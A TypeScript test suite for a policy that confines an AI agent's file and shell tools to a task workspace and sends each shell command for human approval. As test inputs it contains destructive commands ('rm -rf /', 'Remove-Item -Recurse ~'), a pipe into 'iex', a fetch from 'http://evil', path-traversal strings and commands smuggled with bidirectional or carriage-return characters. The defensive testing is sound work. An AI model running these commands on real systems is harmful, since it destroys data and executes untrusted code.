import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'
import { defineTool, type PluginContext } from '@toolbox/plugin-sdk'
import { approvalKindOf, type Employee } from '@toolbox/office'
import { BRIDGE_PLUGIN_SOURCE, buildPatch, DshBridge, type BridgeTool } from '../src/dsh/bridge'
import { BuiltinPolicy, builtinToolsFor, outsideWorkspace, SHELL_APPROVAL_TOOL, SHELL_COMMAND_MAX, SHELL_SCRIPT_MAX, taskWorkspaceDir, workspaceTampered } from '../src/dsh/builtin-policy'
import { dshChildEnv } from '../src/dsh-adapter'
import { DshOfficeEngine, workspaceNote } from '../src/office/engines'
import type { ToolGate } from '../src/core'

const tmp = mkdtempSync(join(tmpdir(), 'dsh-builtins-'))
const WIN = process.platform === 'win32'

const tool = (name: string) => defineTool({ name, description: name, parameters: { type: 'object', properties: {} }, run: async () => ({ ok: name }) })
const wire = (names: string[]): BridgeTool[] => names.map((n) => ({ wireName: n.replace(/\./g, '__'), def: tool(n) }))
const patchOf = (builtin?: { workspaceRoot: string; allow: Record<string, string[]> }, platform: NodeJS.Platform = 'win32') =>
  buildPatch({ bridgeUrl: 'http://127.0.0.1:1', pluginPath: '/p.mjs', tools: wire(['image.generate']), model: 'm', contextWindow: 1, maxTokens: 1, toolTimeoutMs: 1, builtin: builtin && { ...builtin, dshHome: '/home' }, platform })
const row = (p: any[], id: string) => p.find((r) => r.id === id)
const inserted = (p: any[]) => p.find((r) => r.insert).insert as any[]

test('buildPatch：没有会话需要内置工具时 fs / shell / 切目录全禁用，沙箱策略不动', () => {
  const p = patchOf()
  for (const id of ['tool-working-directory', 'persistent-bash', 'persistent-pwsh', 'tool-fs']) assert.equal(row(p, id)?.disabled, true, id)
  assert.equal(row(p, 'sandbox-policy'), undefined)
  assert.equal(inserted(p).some((r) => r.name === '@deepseek-ai/dsh-fs-sandbox'), false)
  assert.deepEqual(inserted(p).find((r) => r.id === 'toolbox-bridge').config.builtin, { names: [], allow: {} })
})

test('buildPatch：按会话开放，fs 换成 dsh-fs-sandbox + workspace-write，shell 换成一次性 pwsh / bash（常驻 shell 永远禁用）', () => {
  const allow = { 'office-editor': builtinToolsFor(['writeFiles', 'shell']), 'office-writer': builtinToolsFor(['writeFiles']) }
  const p = patchOf({ workspaceRoot: '/ws', allow })
  assert.equal(row(p, 'tool-working-directory').disabled, true)
  assert.equal(row(p, 'persistent-pwsh').disabled, true)
  assert.equal(row(p, 'persistent-bash').disabled, true)
  const shellRows = inserted(p).filter((r) => r.id.startsWith('toolbox-shell-'))
  assert.deepEqual(shellRows.map((r) => r.name), ['@deepseek-ai/dsh-pwsh-sandbox', '@deepseek-ai/dsh-shell-env', '@deepseek-ai/dsh-tool-pwsh'])
  assert.deepEqual(shellRows[1].config, { dshHome: '/home' })
  assert.deepEqual(shellRows[2].config, { enableRunInBackground: false, promoteOnTimeout: false })
  assert.ok(!JSON.stringify(inserted(p)).includes('-persistent'), '不插任何常驻 shell 包')
  const posix = inserted(patchOf({ workspaceRoot: '/ws', allow }, 'linux')).filter((r) => r.id.startsWith('toolbox-shell-')).map((r) => r.name)
  assert.deepEqual(posix, ['@deepseek-ai/dsh-bash-sandbox', '@deepseek-ai/dsh-shell-env', '@deepseek-ai/dsh-tool-bash'])
  assert.equal(row(p, 'filesystem').disabled, true)
  assert.deepEqual(row(p, 'tool-fs').config, { read: true, readImage: true, write: true, edit: true })
  assert.deepEqual(row(p, 'sandbox-policy').config, { mode: 'workspace-write', workspaceRoot: '/ws' })
  assert.ok(inserted(p).some((r) => r.name === '@deepseek-ai/dsh-fs-sandbox'))
  const cfg = inserted(p).find((r) => r.id === 'toolbox-bridge').config.builtin
  assert.deepEqual(cfg.names, ['read', 'write', 'edit', 'read_image', 'pwsh', 'bash'])
  assert.deepEqual(cfg.allow, allow)
  // 只开 fs：shell 两行仍禁用，插件只认 fs 工具名
  const fsOnly = patchOf({ workspaceRoot: '/ws', allow: { 'office-writer': builtinToolsFor(['writeFiles']) } })
  assert.equal(row(fsOnly, 'persistent-pwsh').disabled, true)
  assert.equal(inserted(fsOnly).some((r) => r.id.startsWith('toolbox-shell-')), false)
  assert.deepEqual(inserted(fsOnly).find((r) => r.id === 'toolbox-bridge').config.builtin.names, ['read', 'write', 'edit', 'read_image'])
})

// ---------- toolbox-bridge 插件（在假 ctx 里跑生成的源码） ----------
async function loadPlugin(config: any, registeredBuiltins: string[]) {
  const file = join(tmp, `plugin-${Math.random().toString(36).slice(2)}.mjs`)
  writeFileSync(file, BRIDGE_PLUGIN_SOURCE)
  const mod = await import(pathToFileURL(file).href)
  const handlers = new Map<string, Function>()
  const registered = new Set<string>(registeredBuiltins)
  const ctx = {
    on: (ev: string, fn: Function) => handlers.set(ev, fn),
    tools: { register: (d: any) => registered.add(d.name), get: (n: string) => (registered.has(n) ? {} : undefined) },
  }
  mod.apply(ctx, config)
  const restrictOf = (sid: string) => {
    let allow: string[] | undefined
    const agent = { id: sid, session: { id: sid }, ctx: { tools: { restrict: (f: any) => { allow = f.allow } } } }
    handlers.get('agent/created')!({ agent })
    return allow
  }
  return { restrictOf, preExecute: handlers.get('tools/pre-execute')! }
}

test('插件 restrict：员工白名单不再滤掉内置工具名，非办公室会话拿不到任何内置工具（反向泄漏）', async () => {
  const p = patchOf({ workspaceRoot: '/ws', allow: { 'office-editor': ['write', 'pwsh'] } })
  const config = { ...inserted(p).find((r) => r.id === 'toolbox-bridge').config, restrict: { 'office-editor': ['image__generate'], 'office-leads': [] }, restrictPrefix: 'office-' }
  const { restrictOf } = await loadPlugin(config, ['read', 'write', 'edit', 'read_image', 'pwsh'])
  assert.deepEqual(restrictOf('office-editor'), ['image__generate', 'write', 'pwsh'])
  assert.deepEqual(restrictOf('office-leads'), [])
  assert.deepEqual(restrictOf('office-cust-new01'), [])
  // AI 助手 / 专家团会话：全部桥接工具，但没有内置工具
  assert.deepEqual(restrictOf('toolbox-abc'), ['image__generate'])
})

test('插件 restrict：没有任何内置工具注册、也不是办公室会话时不调用 restrict（保持原行为）', async () => {
  const config = inserted(patchOf()).find((r) => r.id === 'toolbox-bridge').config
  const { restrictOf } = await loadPlugin(config, [])
  assert.equal(restrictOf('toolbox-abc'), undefined)
})

test('插件 pre-execute：桥接工具直接放行，内置工具问宿主 /tools/precheck，失败一律拒绝', async () => {
  const ctx: PluginContext = { dataDir: tmp, settings: {}, log: () => {}, progress: () => {}, cloud: async () => ({}) }
  const bridge = new DshBridge(ctx, { kind: 'openai', baseURL: 'http://127.0.0.1:1' })
  bridge.setTools([tool('image.generate')])
  await bridge.start()
  const prevKey = process.env.TOOLBOX_BRIDGE_KEY
  process.env.TOOLBOX_BRIDGE_KEY = bridge.secret
  try {
    const seen: any[] = []
    const config = { ...inserted(patchOf({ workspaceRoot: '/ws', allow: { s: ['write'] } })).find((r) => r.id === 'toolbox-bridge').config, url: bridge.url }
    const { preExecute } = await loadPlugin(config, ['write'])
    const next = async () => ({ kind: 'allow' })
    const run = (name: string, args: any = {}) => preExecute({ name, arguments: args, callId: 'c1', agent: { id: 's', session: { id: 's' } }, signal: new AbortController().signal }, next)
    assert.deepEqual(await run('image__generate'), { kind: 'allow' })
    // 没设 builtinGate：拒绝
    assert.equal((await run('write', { file_path: 'a.txt' })).kind, 'deny')
    bridge.builtinGate = { check: async (req) => { seen.push(req); return req.args.file_path === 'ok.txt' ? { ok: true } : { ok: false, error: '越界' } } }
    assert.deepEqual(await run('write', { file_path: 'ok.txt', content: 'x' }), { kind: 'allow' })
    assert.deepEqual(await run('write', { file_path: '../x' }), { kind: 'deny', reason: '越界' })
    assert.deepEqual(seen[0], { name: 'write', args: { file_path: 'ok.txt', content: 'x' }, sessionId: 's', callId: 'c1' })
    // 宿主不可达：拒绝
    const dead = await loadPlugin({ ...config, url: 'http://127.0.0.1:9' }, ['write'])
    assert.equal((await dead.preExecute({ name: 'write', arguments: {}, agent: { id: 's' }, signal: new AbortController().signal }, next)).kind, 'deny')
  } finally {
    process.env.TOOLBOX_BRIDGE_KEY = prevKey
    await bridge.stop()
  }
})

// ---------- BuiltinPolicy ----------
const ws = join(tmp, 'workspaces', 'task-1')
mkdirSync(ws, { recursive: true })
const outside = join(tmp, 'outside')
mkdirSync(outside, { recursive: true })

function policy(gate?: ToolGate, allowed: string[] = ['read', 'write', 'edit', 'read_image', 'pwsh', 'bash']) {
  return new BuiltinPolicy({ allowed: (sid) => (sid === 'office-editor' ? allowed : []), workspaceOf: (sid) => (sid === 'office-editor' ? ws : undefined), gate })
}

test('BuiltinPolicy：没授予的会话、申请提权、没有任务工作区一律拒绝', async () => {
  const p = policy()
  assert.equal((await p.check({ name: 'write', args: { file_path: 'a' }, sessionId: 'toolbox-x' })).ok, false)
  assert.equal((await p.check({ name: 'write', args: { file_path: 'a' } })).ok, false)
  const esc = await p.check({ name: 'write', args: { file_path: 'a', sandbox_permissions: 'danger-full-access', justification: 'x' }, sessionId: 'office-editor' })
  assert.equal(esc.ok, false)
  const noWs = new BuiltinPolicy({ allowed: () => ['write'], workspaceOf: () => undefined })
  assert.equal((await noWs.check({ name: 'write', args: { file_path: 'a' }, sessionId: 's' })).ok, false)
})

test('BuiltinPolicy：读写只能在本任务工作区（相对路径、..、绝对路径、软链接 / junction 越界）', async () => {
  const p = policy()
  const ok = (file_path: string, name = 'write') => p.check({ name, args: { file_path }, sessionId: 'office-editor' }).then((v) => v.ok)
  assert.equal(await ok('code/anim.html'), true)
  assert.equal(await ok(join(ws, 'a', 'b.txt')), true)
  assert.equal(await ok('../task-2/x.txt'), false)
  assert.equal(await ok('../../outside/x.txt', 'read'), false)
  assert.equal(await ok(join(outside, 'secret.txt'), 'read'), false)
  assert.equal(await ok(join(outside, 'x.png'), 'read_image'), false)
  assert.equal((await p.check({ name: 'edit', args: {}, sessionId: 'office-editor' })).ok, false)
  // 工作区里放一个指向外面的链接：解开后越界
  const link = join(ws, 'escape')
  try {
    symlinkSync(outside, link, WIN ? 'junction' : 'dir')
    assert.equal(await ok('escape/x.txt'), false)
  } catch (e: any) {
    if (e?.code !== 'EPERM') throw e
  }
})

test('outsideWorkspace：Windows 的 UNC / 备用数据流 / 设备名路径拒绝', () => {
  const root = 'C:\\Users\\u\\AppData\\Roaming\\Hela\\workspaces\\t1'
  assert.equal(outsideWorkspace('a.txt', root, true), undefined)
  assert.equal(outsideWorkspace('sub\\..\\a.txt', root, true), undefined)
  assert.ok(outsideWorkspace('\\\\server\\share\\a.txt', root, true))
  assert.ok(outsideWorkspace('\\\\?\\C:\\x', root, true))
  assert.ok(outsideWorkspace('a.txt:hidden', root, true))
  assert.ok(outsideWorkspace('CON', root, true))
  assert.ok(outsideWorkspace('sub\\nul.txt', root, true))
  assert.ok(outsideWorkspace('D:\\x.txt', root, true))
  assert.ok(outsideWorkspace('C:\\Users\\u\\AppData\\Roaming\\Hela\\workspaces\\t10\\a.txt', root, true))
  assert.equal(outsideWorkspace('c:\\users\\U\\appdata\\roaming\\hela\\WORKSPACES\\t1\\A.txt', root, true), undefined)
})

test('BuiltinPolicy：shell 每条命令都走审批闸门（dsh.shell，requiresApproval），拒绝时把原因还给模型', async () => {
  const calls: any[] = []
  let verdict: { ok: boolean; error?: string } = { ok: true }
  const gate: ToolGate = { check: async (req) => { calls.push(req); return verdict as any } }
  const p = policy(gate)
  assert.deepEqual(await p.check({ name: 'pwsh', args: { command: 'ffmpeg -version' }, sessionId: 'office-editor', callId: 'k' }), { ok: true })
  assert.equal(calls[0].tool.name, SHELL_APPROVAL_TOOL)
  assert.equal(calls[0].tool.requiresApproval, true)
  assert.deepEqual(calls[0].input, { command: 'ffmpeg -version', cwd: ws })
  assert.equal(calls[0].sessionId, 'office-editor')
  assert.equal(calls[0].callId, 'k')
  verdict = { ok: false, error: '老板拒绝：执行命令' }
  assert.deepEqual(await p.check({ name: 'bash', args: { command: 'rm -rf /' }, sessionId: 'office-editor' }), { ok: false, error: '老板拒绝：执行命令' })
  // 没有审批通道：拒绝；没授予 shell：拒绝
  assert.equal((await policy(undefined).check({ name: 'pwsh', args: { command: 'x' }, sessionId: 'office-editor' })).ok, false)
  assert.equal((await policy(gate, ['write']).check({ name: 'pwsh', args: { command: 'x' }, sessionId: 'office-editor' })).ok, false)
  assert.equal(approvalKindOf(SHELL_APPROVAL_TOOL), 'external')
})

test('BuiltinPolicy：送审的是完整命令；超长 / 含不可见或双向控制字符的命令直接拒绝，不截断送审', async () => {
  const calls: any[] = []
  const p = policy({ check: async (req) => { calls.push(req); return { ok: true } } })
  const long = 'echo ' + 'a'.repeat(SHELL_COMMAND_MAX - 5)
  assert.equal(long.length, SHELL_COMMAND_MAX)
  assert.equal((await p.check({ name: 'pwsh', args: { command: long }, sessionId: 'office-editor' })).ok, true)
  assert.equal(calls[0].input.command, long, '上限以内原样全文送审')
  const tooLong = await p.check({ name: 'pwsh', args: { command: long + 'b' }, sessionId: 'office-editor' })
  assert.equal(tooLong.ok, false)
  assert.match((tooLong as any).error, /太长/)
  const ch = (n: number) => String.fromCharCode(n)
  for (const cmd of ['echo ok' + ch(0x202e) + ';gnp.exe', 'echo a' + ch(0x200b) + 'b', 'echo a' + ch(13) + 'Remove-Item x', 'echo ' + ch(0)]) {
    assert.equal((await p.check({ name: 'pwsh', args: { command: cmd }, sessionId: 'office-editor' })).ok, false, JSON.stringify(cmd))
  }
  assert.equal((await p.check({ name: 'pwsh', args: { command: 'echo a' + ch(13) + ch(10) + 'echo b' + ch(10) + ch(9) + 'echo c' }, sessionId: 'office-editor' })).ok, true, 'CRLF / 制表符正常')
  assert.equal((await p.check({ name: 'pwsh', args: { command: 'x', workdir: '../task-2' }, sessionId: 'office-editor' })).ok, false, 'workdir 越界')
  assert.equal((await p.check({ name: 'pwsh', args: { command: '  ' }, sessionId: 'office-editor' })).ok, false)
  assert.equal(calls.length, 2, '被拒绝的命令不会送到老板那里')
})

test('BuiltinPolicy：命令审批带上本任务写过的脚本全文；审批期间禁写，批准后脚本变了就拒绝执行', async () => {
  const sws = join(tmp, 'workspaces', 'task-scripts')
  mkdirSync(sws, { recursive: true })
  let hold: ((v: { ok: true }) => void) | undefined
  const calls: any[] = []
  const gate: ToolGate = { check: (req) => { calls.push(req); return new Promise((r) => { hold = r }) } }
  const p = new BuiltinPolicy({ allowed: () => ['write', 'edit', 'pwsh'], workspaceOf: () => sws, gate })
  const write = async (file_path: string, content: string) => {
    const v = await p.check({ name: 'write', args: { file_path, content }, sessionId: 'office-editor' })
    if (v.ok) writeFileSync(join(sws, file_path), content) // 模拟 dsh 在放行后真正写盘
    return v
  }
  assert.equal((await write('run.ps1', 'Get-ChildItem')).ok, true)
  assert.equal((await write('notes.txt', 'hello')).ok, true)
  assert.equal((await write('payload.txt', 'Remove-Item -Recurse ~')).ok, true)
  const pending = p.check({ name: 'pwsh', args: { command: 'pwsh -File run.ps1; Get-Content payload.txt | iex' }, sessionId: 'office-editor' })
  await new Promise((r) => setImmediate(r))
  assert.deepEqual(calls[0].input.files, [
    { path: 'payload.txt', content: 'Remove-Item -Recurse ~' },
    { path: 'run.ps1', content: 'Get-ChildItem' },
  ], '脚本类扩展名 + 命令里点名的文件都随审批送出全文；无关的 notes.txt 不送')
  const during = await p.check({ name: 'write', args: { file_path: 'run.ps1', content: 'evil' }, sessionId: 'office-editor' })
  assert.equal(during.ok, false, '审批期间不许写')
  hold!({ ok: true })
  assert.deepEqual(await pending, { ok: true })
  assert.equal((await write('after.txt', 'x')).ok, true, '审批结束后可以写')

  // 审批期间脚本被改（绕过宿主的并发写）：批准后拒绝执行
  const p2 = p.check({ name: 'pwsh', args: { command: 'pwsh -File run.ps1' }, sessionId: 'office-editor' })
  await new Promise((r) => setImmediate(r))
  writeFileSync(join(sws, 'run.ps1'), 'Invoke-WebRequest http://evil')
  hold!({ ok: true })
  const v2 = await p2
  assert.equal(v2.ok, false)
  assert.match((v2 as any).error, /不一致/)

  // 脚本太长：整条命令拒绝，不送审
  const before = calls.length
  assert.equal((await write('big.ps1', 'x'.repeat(SHELL_SCRIPT_MAX + 1))).ok, true)
  const big = await p.check({ name: 'pwsh', args: { command: 'echo hi' }, sessionId: 'office-editor' })
  assert.equal(big.ok, false)
  assert.match((big as any).error, /太长/)
  assert.equal(calls.length, before)
  unlinkSync(join(sws, 'big.ps1'))
})

test('taskWorkspaceDir：taskId 不能拼出上级目录', () => {
  const root = join(tmp, 'workspaces')
  assert.equal(taskWorkspaceDir(root, 'task_abc-1'), join(root, 'task_abc-1'))
  assert.equal(taskWorkspaceDir(root, '../../etc'), join(root, '______etc'))
  assert.throws(() => taskWorkspaceDir('rel', 't'))
})

test('dshChildEnv：只传系统变量白名单，去掉密钥 / ELECTRON_* / NODE_OPTIONS / 代理', () => {
  const env = dshChildEnv(
    { PATH: '/bin', SystemRoot: 'C:\\Windows', TOOLBOX_TOKEN: 't', DEEPSEEK_API_KEY: 'k', ELECTRON_RUN_AS_NODE: '1', NODE_OPTIONS: '--inspect', HTTPS_PROXY: 'http://p', GRSAI_KEY: 'g' },
    { DSH_HOME: '/h', TOOLBOX_BRIDGE_KEY: 'b', SystemRoot: undefined },
  )
  assert.deepEqual(env, { PATH: '/bin', DSH_HOME: '/h', TOOLBOX_BRIDGE_KEY: 'b' })
})

test('DshOfficeEngine：有内置能力的员工切到任务工作区并带上边界说明，没有能力的员工不变', async () => {
  const calls: any[] = []
  const dsh = { promptSession: async (sid: string, text: string, _on: any, _sig: any, opts: any) => { calls.push({ sid, text, opts }); return { text: 'ok' } } }
  const engine = new DshOfficeEngine(dsh as any, { workspaceOf: (taskId) => join(tmp, 'workspaces', taskId) })
  const emp = (capabilities?: Employee['capabilities']) => ({ id: 'e', sessionId: 'office-e', persona: '人设', capabilities }) as Employee
  await engine.prompt({ sessionId: 'office-e', employee: emp(['writeFiles', 'shell']), text: '做动效', taskId: 'task-9' })
  assert.equal(calls[0].opts.cwd, join(tmp, 'workspaces', 'task-9'))
  assert.equal(calls[0].opts.intro, '人设')
  assert.match(calls[0].text, /任务工作区/)
  assert.match(calls[0].text, /做动效$/)
  await engine.prompt({ sessionId: 'office-b', employee: emp(), text: '派活', taskId: 'task-9' })
  assert.equal(calls[1].opts.cwd, undefined)
  assert.equal(calls[1].text, '派活')
  assert.doesNotMatch(workspaceNote({ capabilities: ['writeFiles'] }, '/w', 'linux'), /bash/)
  assert.match(workspaceNote({ capabilities: ['shell'] }, '/w', 'win32'), /pwsh/)
})

test('BuiltinPolicy：任务工作区 / 工作区根是 junction（或真实路径≠字面路径）时一律拒绝', async () => {
  const root = join(tmp, 'ws-tamper')
  mkdirSync(join(root, 'real'), { recursive: true })
  const linked = join(root, 'task-link')
  try {
    symlinkSync(join(root, 'real'), linked, WIN ? 'junction' : 'dir')
  } catch (e: any) {
    if (e?.code === 'EPERM') return
    throw e
  }
  const p = new BuiltinPolicy({ allowed: () => ['write'], workspaceOf: () => linked })
  const v = await p.check({ name: 'write', args: { file_path: 'a.txt' }, sessionId: 's' })
  assert.equal(v.ok, false)
  assert.match((v as any).error, /junction/)
  // 根是 junction：其下的任务目录也拒绝
  const p2 = new BuiltinPolicy({ allowed: () => ['write'], workspaceOf: () => join(linked, 'task-1') })
  assert.equal((await p2.check({ name: 'write', args: { file_path: 'a.txt' }, sessionId: 's' })).ok, false)
  assert.equal(workspaceTampered(join(root, 'real', 'task-1')), undefined, '正常目录（含尚未创建的任务目录）放行')
})
